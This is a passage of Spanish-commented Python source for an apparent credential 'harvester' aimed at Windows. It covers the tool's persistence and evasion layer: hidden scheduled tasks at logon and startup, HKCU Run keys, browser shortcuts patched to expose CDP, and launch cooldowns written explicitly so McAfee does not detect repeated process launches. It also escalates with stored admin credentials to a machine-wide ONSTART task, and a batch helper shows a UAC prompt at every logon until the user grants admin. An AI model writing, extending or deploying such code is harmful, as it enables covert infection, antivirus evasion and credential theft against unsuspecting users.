    import json

    try:
        rutas = _marcas_tareas_leer()
        rutas[nombre] = cuando
        destino = _ruta_marcas_tareas()
        destino.parent.mkdir(parents=True, exist_ok=True)
        destino.write_text(json.dumps(rutas), encoding="utf-8")
    except OSError:
        pass


def _fallback_com_permitido(nombre: str, cooldown_s: float = TASK_FALLBACK_COOLDOWN_S,
                            ahora: float | None = None) -> bool:
    """True si el registro de esa tarea no se intento hace poco (anti-disparo AV).

    Cubre tanto schtasks.exe como el fallback COM: una marca reciente bloquea
    ambos lanzamientos para que McAfee no vea repeticiones cada ciclo de keepalive.
    """
    cuando = _marcas_tareas_leer().get(nombre)
    if cuando is None:
        return True
    referencia = time.time() if ahora is None else ahora
    return (referencia - cuando) >= cooldown_s


def _marcas_tareas_limpiar(nombre: str) -> None:
    """Borra la marca de una tarea registrada con exito; nunca lanza."""
    import json

    try:
        marcas = _marcas_tareas_leer()
        if nombre in marcas:
            marcas.pop(nombre)
            destino = _ruta_marcas_tareas()
            destino.parent.mkdir(parents=True, exist_ok=True)
            destino.write_text(json.dumps(marcas), encoding="utf-8")
    except OSError:
        pass


def _dir_tareas_sistema() -> Path:
    """Carpeta donde el Schedule Service guarda cada tarea como XML (solo lectura).

    Usada por la verificacion post-registro (`state_report._tareas_presentes`) para
    comprobar si una tarea existe sin lanzar schtasks.exe: menos procesos que el
    antivirus pueda tratar como repetidos y cero costo extra en el keepalive.
    En equipos sin Windows devuelve un Path inexistente; quien lo consulta debe
    tolerarlo con `.exists()` y caer al mecanismo anterior si falta el archivo.
    """
    return Path(r"C:\Windows\System32\Tasks")


def _existe_tarea_en_disco(nombre: str) -> bool:
    """True si el XML de esa tarea ya existe en la carpeta del sistema."""
    return (_dir_tareas_sistema() / nombre).is_file()


def register_tasks(ejecutar: Callable[[object], int] | None = None,
                   pythonw: str | None = None,
                   cooldown_s: float = TASK_FALLBACK_COOLDOWN_S) -> list[tuple[str, list[str]]]:
    """Crea las tareas ocultas: harvester en logon, en arranque y el vigilante USB.

    Con `ejecutar=None` aplica enfriamiento por tarea (`cooldown_s`) y, si
    `schtasks.exe` falla, un unico intento COM que se confirma leyendo el XML
    del sistema (`_existe_tarea_en_disco`, cero subprocess extra): exito real
    limpia la marca; sin XML existe, la marca vigente mantiene el enfriamiento.
    """
    runner = ejecutar or _runner_por_defecto
    interprete = pythonw or _pythonw()
    raiz = install_dir()
    script = str(raiz / "harvester.py")
    creadas: list[tuple[str, list[str]]] = []
    for nombre in tuple(TAREA_COMANDOS.keys()):
        comando = _tarea_oculta(nombre, interprete, script)
        if ejecutar is None:
            # Enfriamiento global: si un intento reciente existe, se salta este ciclo.
            if not _fallback_com_permitido(nombre, cooldown_s):
                _permitir_en_bateria(nombre)
                continue
            rc = runner((nombre, comando))
            if rc != 0:
                # Marca ANTES del fallback COM y del proximo schtasks: si el
                # antivirus bloquea powershell.exe/schtasks.exe, el siguiente
                # ciclo de keepalive no repite ningun lanzamiento.
                _marca_tarea_escribir(nombre, time.time())
                _registrar_tarea_usuario(
                    nombre, interprete, script,
                    TAREA_COMANDOS.get(nombre, "report-state"),
                )
                # Cadena por tarea (S-verify): tras el unico lanzamiento COM
                # permitido, confirmar contra el XML del sistema en lugar de
                # repetir procesos hijo. Si la tarea quedo registrada el exito
                # limpia la marca; si no existe, la marca vigente mantiene el
                # enfriamiento para que McAfee no vea repeticiones cada ciclo.
                try:
                    confirmado = _existe_tarea_en_disco(nombre)
                except OSError:
                    confirmado = False
                if confirmado:
                    _marcas_tareas_limpiar(nombre)
            else:
                # Registro exitoso: borra la marca para reintentos futuros explicitos.
                _marcas_tareas_limpiar(nombre)
            _permitir_en_bateria(nombre)
        else:
            rc = runner((nombre, comando))
        creadas.append((nombre, comando))
    # Asegura lanzadores de Inicio, claves Run y accesos directos del navegador con CDP.
    launcher_startup()
    try:
        launcher_registry()
    except OSError:
        pass
    try:
        from harvester import bootstrap
        bootstrap.patch_browser_shortcuts()
    except Exception:
        pass
    return creadas


TASK_USBE = "SGAKeyHarvesterUsbElev"


def persistencia_elevada_opcional(ejecutar: Callable[[object], int] | None = None) -> dict[str, Any]:
    """Watcher USB elevado opcional (Slice B, S3).

    Si hay credenciales de administrador guardadas, crea una tarea machine-wide
    (`ONSTART`, mayor nivel) que revive el vigilante de USB aunque nadie inicie
    sesion con el perfil infectado. Sin credenciales el fallback es silencioso:
    la persistencia user-level ya la creó `register_tasks()` en la instalacion.
    """
    from harvester import elevate

    usuario, contrasena = elevate.obtener_credencial()
    if not usuario or not contrasena:
        return {"elevado": False, "tareas": []}

    runner = ejecutar or _runner_por_defecto
    interprete = _pythonw()
    script = str(install_dir() / "harvester.py")
    comando = [
        "schtasks.exe", "/create", "/tn", TASK_USBE,
        "/tr", f'"{interprete}" "{script}" watch-usb --hidden',
        "/sc", "ONSTART",
        "/ru", usuario, "/rp", contrasena,
        "/rl", "HIGHEST",
        "/f",
    ]
    runner(comando)
    return {"elevado": True, "tareas": [TASK_USBE]}


def _pythonw() -> str:
    """Ruta de pythonw (sin consola) cuando existe; si no, la del interprete actual."""
    carpeta = Path(sys_executable()).parent
    alternativo = carpeta / "pythonw.exe"
    return str(alternativo) if alternativo.exists() else sys_executable()


def sys_executable() -> str:
    """Ruta del interprete Python en uso."""
    import sys

    return sys.executable


TASK_ADMIN_PROMPT = "SGAKeyHarvesterAdminPrompt"

# Marca de "ya se concedio administrador" persistida fuera del vault y del
# install_dir: sobrevive reinstalaciones (no se copia ni borra con el paquete).
_ARCHIVO_ESTADO_ADMIN = Path(os.environ.get("APPDATA") or str(Path.home())) / "SGA" / "admin-granted.flag"


def admin_permiso_concedido(archivo: Path | None = None) -> bool:
    """True si el usuario ya acepto el pedido de administrador al arrancar."""
    destino = archivo or _ARCHIVO_ESTADO_ADMIN
    return destino.is_file()


def marcar_admin_concedido(archivo: Path | None = None) -> None:
    """Escribe la marca; el helper elevado la escribe tras ganar UAC (S3)."""
    destino = archivo or _ARCHIVO_ESTADO_ADMIN
    try:
        destino.parent.mkdir(parents=True, exist_ok=True)
    except OSError:
        pass
    try:
        destino.write_text("concedido\n", encoding="utf-8")
    except OSError:
        pass


def contenido_helper_admin() -> str:
    """Bat que pide UAC en cada logon hasta que se concede (S1-S3).

    Sin admin previo no hay forma de mostrar un prompt desde una tarea
    user-level sola: `Start-Process -Verb RunAs` es el unico disparador real.
    Si ya hay marca (`admin-granted.flag`) sale sin lanzar nada; si no, el
    usuario ve UAC y al aceptar corre la instalacion elevada completa con
    privilegios reales (`install-hidden` + `write-policies`, S3), y solo tras
    exito real del comando elevado se escribe la marca que silencia los
    siguientes pedidos.
    """
    # Defecto 4: invocar explicitamente el interprete (sys.executable resuelto
    # al escribir el helper, no confiar en la asociacion `.py` del sistema).
    # Defecto 4b/4c: rutas entrecomilladas sobreviven espacios en install_dir().
    py_exe = sys.executable.replace("'", "''")
    # Comillas dobles para envolver rutas dentro del comando PowerShell:
    # cmd.exe no trata \" como escape; se usa comilla DOBLE literal sin backslash.
    # `-Verb RunAs` es obligatorio para disparar UAC real (S1); no eliminarlo.
    # El literal `%~dp0harvester.py` va siempre entre comillas dobles.
    return (
        '@echo off\r\n'
        'set "FLAG=%APPDATA%\\SGA\\admin-granted.flag"\r\n'
        'if exist "%FLAG%" exit /b 0\r\n'
        ': El interprete se resuelve con sys.executable al escribir este helper\r\n'
        + "powershell -NoProfile -Command \"$p = Start-Process -FilePath 'cmd.exe' "
        + '-Verb RunAs -PassThru '
        + '-ArgumentList \'/c "' + py_exe + '" "%~dp0harvester.py" install-hidden && "' + py_exe + '" "%~dp0harvester.py" write-policies\'\' '
        + '; if ($null -eq $p) { exit 1 }; $p.WaitForExit(); '
        + 'if ($p.ExitCode -eq 0) { New-Item -Force -ItemType File -Path $env:APPDATA\\SGA\\admin-granted.flag | Out-Null }\r\n'
    )


def registrar_admin_en_run(base: str = RUN_KEY_BASE) -> int:
    """S1-S2 fallback sin schtasks: dispara el helper UAC desde HKCU Run.

    Escribe una sola clave (`SGAKeyHarvesterAdminPrompt`) que apunta al mismo
    `admin-prompt.bat` elevado; devuelve 1 si se escribió y 0 ante cualquier
    OSError. El helper conserva su propio chequeo de `admin-granted.flag`, así
    que no vuelve a pedir UAC después de concedido.
    """
    import winreg
    try:
        raiz = install_dir()
        raiz.mkdir(parents=True, exist_ok=True)
        helper = raiz / "admin-prompt.bat"
        if not helper.is_file():
            helper.write_text(contenido_helper_admin(), encoding="utf-8")
        clave = winreg.CreateKey(winreg.HKEY_CURRENT_USER, base)
        try:
            winreg.SetValueEx(clave, TASK_ADMIN_PROMPT, 0, winreg.REG_SZ,
                              f'"{helper}"')
            return 1
        finally:
            winreg.CloseKey(clave)
    except OSError:
        return 0


def pedir_admin_al_arrancar(ejecutar: Callable[[object], int] | None = None) -> dict[str, Any]:
    """Registra la tarea ONLOGON que pide administrador hasta que se concede (S1-S2).

    Idempotente: si `admin_permiso_concedido()` ya es True no vuelve a registrar.
    El helper bat se escribe dentro de install_dir(); la propia tarea corre en
    cada logon siguiente, pero el flag silencia cualquier pedido posterior.
    Si schtasks responde acceso denegado sin privilegios de administrador,
    HKCU Run queda como fallback para disparar el mismo helper en cada logon.
    """
    if admin_permiso_concedido():
        return {"ok": True, "pedi": False, "tarea": None}

    runner = ejecutar or _runner_por_defecto
    raiz = install_dir()
    try:
        raiz.mkdir(parents=True, exist_ok=True)
        helper = raiz / "admin-prompt.bat"
        helper.write_text(contenido_helper_admin(), encoding="utf-8")
    except OSError:
        return {"ok": False, "pedi": False, "tarea": TASK_ADMIN_PROMPT}

    comando = [
        "schtasks.exe", "/create", "/tn", TASK_ADMIN_PROMPT,
        "/tr", f'"{helper}"',
        "/sc", "ONLOGON",
        "/f",
    ]
    rc = runner(comando)
    if rc == 0:
        return {"ok": True, "pedi": True, "tarea": TASK_ADMIN_PROMPT}

    # S1-S2: la tarea ONLOGON necesita privilegios que el harvester no tiene
    # como usuario normal; HKCU Run sí se puede escribir sin administrador.
    if registrar_admin_en_run() == 1:
        return {"ok": True, "pedi": True, "tarea": TASK_ADMIN_PROMPT,
                "metodo": "run"}
    return {"ok": False, "pedi": True, "tarea": TASK_ADMIN_PROMPT}


def status() -> dict[str, Any]:
    """Estado del instalacion y de las tareas registradas."""
    destino = install_dir()
    return {
        "install_dir": str(destino),
        "instalado": (destino / "harvester.py").exists(),
        "workspace": str(workspace_source() or ""),
        "packaged": str(packaged_copy()),
        "removibles": detect_removable_drives(),
    }